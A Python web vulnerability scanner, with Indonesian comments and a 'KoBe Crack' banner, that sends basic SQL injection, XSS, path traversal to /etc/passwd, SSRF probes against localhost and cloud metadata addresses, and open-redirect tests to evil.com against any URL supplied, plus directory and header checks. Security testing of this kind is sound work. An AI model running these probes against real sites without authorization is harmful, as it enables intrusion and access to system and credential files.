```python
import requests
from urllib.parse import urljoin, quote, urlparse
from colorama import init, Fore, Style
import sys
import re

init(autoreset=True)

# Warna untuk output
RED = Fore.RED
GREEN = Fore.GREEN
YELLOW = Fore.YELLOW
BLUE = Fore.BLUE
RESET = Style.RESET_ALL

def banner():
    print(RED + r"""
  _   _            _     _____                _   
 | \ | |          | |   /  __ \              | |  
 |  \| | ___  ___ | |_  | /  \/_ __ __ _  ___| | __
 | . ` |/ _ \/ _ \| __| | |   | '__/ _` |/ __| |/ /
 | |\  |  __/ (_) | |_  | \__/\ | | (_| | (__|   < 
 \_| \_/\___|\___/ \__|  \____/_|  \__,_|\___|_|\_\
                                                   
    KoBe Crack - Vulnerability Assessment Script
    """ + RESET)

def check_status(url):
    try:
        resp = requests.get(url)
        return resp.status_code == 200
    except Exception:
        return False

# === SQL Injection ===
def test_sql_injection(base_url):
    print(BLUE + "\n[+] Testing SQL Injection..." + RESET)
    payloads = ["'", "')", "';", '"', '")', '";']
    endpoints = ["/artists.php?artist=1", "/product.php?pic=1"]
    for endpoint in endpoints:
        for payload in payloads:
            test_url = base_url + endpoint + payload
            try:
                response = requests.get(test_url)
                if "mysql" in response.text.lower() or "syntax" in response.text.lower():
                    print(GREEN + f"[SQLi Found] {test_url}" + RESET)
                    return True
            except:
                continue
    print(YELLOW + "[No SQLi Found]" + RESET)
    return False

# === XSS ===
def test_xss(base_url):
    print(BLUE + "\n[+] Testing Reflected XSS..." + RESET)
    xss_payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg onload=alert('XSS')>"
    ]
    search_url = base_url + "/search.php?search="
    for payload in xss_payloads:
        test_url = search_url + quote(payload)
        try:
            response = requests.get(test_url)
            if payload in response.text:
                print(GREEN + f"[XSS Found] {test_url}" + RESET)
                return True
        except:
            continue
    print(YELLOW + "[No XSS Found]" + RESET)
    return False

# === LFI ===
def test_lfi(base_url):
    print(BLUE + "\n[+] Testing Local File Inclusion (LFI)..." + RESET)
    lfi_payloads = [
        "../../../../etc/passwd",
        "../../../../windows/system32/drivers/etc/hosts"
    ]
    params_to_test = ['page', 'file', 'path', 'dir', 'download']
    for param in params_to_test:
        for payload in lfi_payloads:
            test_url = f"{base_url}?{param}={payload}"
            try:
                response = requests.get(test_url)
                if "root:" in response.text or ":\\windows\\" in response.text.lower():
                    print(GREEN + f"[LFI Found] {test_url}" + RESET)
                    return True
            except:
                continue
    print(YELLOW + "[No LFI Found]" + RESET)
    return False

# === Directory Scanning ===
def scan_directories(base_url):
    print(BLUE + "\n[+] Scanning Common Directories..." + RESET)
    common_dirs = [
        "admin/", "backup/", "config/", "upload/", "images/", "includes/", "js/", "css/",
        "tmp/", "logs/", "database/", "install/", "test/", "old/", "new/", ".git/", ".env/",
        "robots.txt", "sitemap.xml", "phpinfo.php", "info.php"
    ]
    for directory in common_dirs:
        test_url = base_url.rstrip("/") + "/" + directory
        try:
            response = requests.get(test_url)
            if response.status_code == 200:
                print(GREEN + f"[DIR] {test_url}" + RESET)
            elif response.status_code == 403:
                print(YELLOW + f"[FORBIDDEN] {test_url}" + RESET)
        except:
            continue

# === Header Check ===
def check_headers(base_url):
    print(BLUE + "\n[+] Checking Security Headers..." + RESET)
    try:
        resp = requests.get(base_url)
        headers = resp.headers
        print(f"Server: {headers.get('Server', 'Not Found')}")
        print(f"X-Powered-By: {headers.get('X-Powered-By', 'Not Found')}")
        print(f"X-Frame-Options: {headers.get('X-Frame-Options', 'Not Found')}")
        print(f"Strict-Transport-Security: {headers.get('Strict-Transport-Security', 'Not Found')}")
        print(f"Content-Security-Policy: {headers.get('Content-Security-Policy', 'Not Found')}")
    except Exception as e:
        print(RED + f"Error fetching headers: {e}" + RESET)

# === CSRF Check ===
def test_csrf(base_url):
    print(BLUE + "\n[+] Checking for CSRF Protection..." + RESET)
    pages_to_check = ["/", "/login.php"]
    csrf_patterns = [
        r'name=["\']?csrf', r'name=["\']?token', r'hidden.*value=',
        r'anti-csrf', r'xsrf', r'security_token'
    ]
    found_protection = False
    for path in pages_to_check:
        url = base_url + path
        try:
            resp = requests.get(url)
            if "<form" in resp.text.lower():
                for pattern in csrf_patterns:
                    if re.search(pattern, resp.text, re.IGNORECASE):
                        print(GREEN + f"[CSRF Token Found] on {url}" + RESET)
                        found_protection = True
                        break
                else:
                    print(RED + f"[NO CSRF TOKEN] Form found without protection: {url}" + RESET)
        except:
            continue
    if not found_protection:
        print(YELLOW + "[CSRF]: No protection detected on tested pages." + RESET)

# === Open Redirect Check ===
def test_open_redirect(base_url):
    print(BLUE + "\n[+] Testing for Open Redirect..." + RESET)
    redirect_params = ['redirect', 'url', 'next', 'return', 'goto']
    evil_url = "https://evil.com"
    for param in redirect_params:
        test_url = f"{base_url}/?{param}={quote(evil_url)}"
        try:
            response = requests.get(test_url, allow_redirects=False)
            location = response.headers.get('Location', '')
            if evil_url in location:
                print(GREEN + f"[Open Redirect Found] {test_url}" + RESET)
                return True
            elif response.status_code in [301, 302, 303, 307, 308]:
                loc = response.headers.get('Location', '')
                if loc.startswith('http') and urlparse(loc).netloc != urlparse(base_url).netloc:
                    print(GREEN + f"[Open Redirect Suspected] {test_url} → {loc}" + RESET)
                    return True
        except:
            continue
    print(YELLOW + "[No Open Redirect Found]" + RESET)
    return False

# === Clickjacking Check ===
def test_clickjacking(base_url):
    print(BLUE + "\n[+] Testing for Clickjacking..." + RESET)
    try:
        resp = requests.get(base_url)
        headers = resp.headers
        xfo = headers.get("X-Frame-Options", "").lower()
        csp = headers.get("Content-Security-Policy", "").lower()
        if xfo in ["deny", "sameorigin"] or "frame-ancestors" in csp:
            print(GREEN + "[Clickjacking: Protected]" + RESET)
        else:
            print(RED + "[Clickjacking: VULNERABLE - Missing protection headers]" + RESET)
            print("Example PoC HTML:\n")
            print(f"""<iframe width="900" height="600" src="{base_url}"></iframe>""")
    except Exception as e:
        print(RED + f"Error testing clickjacking: {e}" + RESET)

# === SSRF Check ===
def test_ssrf(base_url):
    print(BLUE + "\n[+] Testing for Server-Side Request Forgery (SSRF)..." + RESET)
    ssrf_payloads = [
        "http://127.0.0.1",
        "http://localhost",
        "http://169.254.169.254",  # AWS Metadata
        "http://10.0.0.1",        # Internal IP
        "http://0.0.0.0",
        "http://[::1]",           # IPv6 localhost
        "file:///etc/passwd"      # Local file access attempt
    ]
    # Cek parameter umum yang bisa menerima URL
    ssrf_params = ["url", "src", "link", "download", "file", "redirect_uri", "callback"]
    for param in ssrf_params:
        for payload in ssrf_payloads:
            test_url = f"{base_url}/?{param}={quote(payload)}"
            try:
                response = requests.get(test_url, timeout=5)
                if "root:" in response.text or "localhost" in response.text or "metadata" in response.text:
                    print(GREEN + f"[SSRF Suspected] {test_url}" + RESET)
                    return True
            except requests.exceptions.Timeout:
                print(YELLOW + f"[SSRF Timeout] {test_url}" + RESET)
            except Exception:
                continue
    print(YELLOW + "[No SSRF Found]" + RESET)
    return False

# === Main Function ===
def main():
    banner()
    if len(sys.argv) != 2:
        print(RED + "Usage: python vuln_assessment.py <URL>" + RESET)
        sys.exit(1)

    base_url = sys.argv[1].strip("/")
    print(f"Target: {base_url}")

    if not check_status(base_url):
        print(RED + "Target tidak merespons. Keluar..." + RESET)
        sys.exit(1)

    print(GREEN + "[+] Target aktif. Mulai pengujian menyeluruh..." + RESET)

    # Jalankan semua tes
    test_sql_injection(base_url)
    test_xss(base_url)
    test_lfi(base_url)
    scan_directories(base_url)
    check_headers(base_url)
    test_csrf(base_url)
    test_open_redirect(base_url)
    test_clickjacking(base_url)
    test_ssrf(base_url)

    print(BLUE + "\n[+] Semua pengujian selesai." + RESET)

if __name__ == "__main__":
    main()
